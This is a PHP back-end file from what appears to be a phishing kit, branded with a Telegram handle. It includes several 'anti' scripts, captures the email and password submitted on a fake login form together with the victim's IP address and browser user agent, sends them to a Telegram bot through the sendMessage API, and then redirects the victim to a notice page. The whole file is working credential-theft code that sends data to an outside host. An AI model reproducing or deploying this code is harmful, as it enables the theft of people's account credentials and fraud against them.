<?php

/*

██████╗  █████╗ ██╗  ██╗███████╗██████╗ 
██╔══██╗██╔══██╗██║ ██╔╝██╔════╝██╔══██╗
██████╔╝███████║█████╔╝ █████╗  ██████╔╝
██╔══██╗██╔══██║██╔═██╗ ██╔══╝  ██╔══██╗
██████╔╝██║  ██║██║  ██╗███████╗██║  ██║
╚═════╝ ╚═╝  ╚═╝╚═╝  ╚═╝╚══════╝╚═╝  ╚═╝ https://t.me/BAK34_TMW
                                                                                              
*/
session_start();

include "../anti/anti1.php";
include "../anti/anti2.php";
include "../anti/anti3.php";
include "../anti/anti4.php";
include "../anti/anti5.php";
include "../anti/anti6.php";
include "../anti/anti7.php";



include '../bak3r.php';

$messages = "ㅤㅤㅤ[🔥] 𝑶𝑵𝑬 𝕭𝖞 @BAK34_TMW [🔥]ㅤㅤㅤㅤ\n\n";
$messages .= "💌𝕰𝖒𝖆𝖎𝖑: " . $_POST['username'] . "\n";
$messages .= "🗝𝓟𝖆𝖘𝖘𝖜𝖔𝖗𝖉: " . $_POST['password'] . "\n\n🗑𝓐𝓭𝓻𝓮𝓼𝓼𝓮 𝓘𝓟 : " . $_SERVER['REMOTE_ADDR'] . "\n🛒𝑼𝒔𝒆𝒓 𝑨𝒈𝒆𝒏𝒕 : " . $_SERVER['HTTP_USER_AGENT'] . "";



$data = array(
    'chat_id' => $chatid,
    'text' => $messages
);

$options = array(
    'http' => array(
        'header' => "Content-type: application/x-www-form-urlencoded\r\n",
        'method' => 'POST',
        'content' => http_build_query($data)
    )
);

$context = stream_context_create($options);
$result = file_get_contents("https://api.telegram.org/bot$token/sendMessage", false, $context);


header("Location: ../notice.php");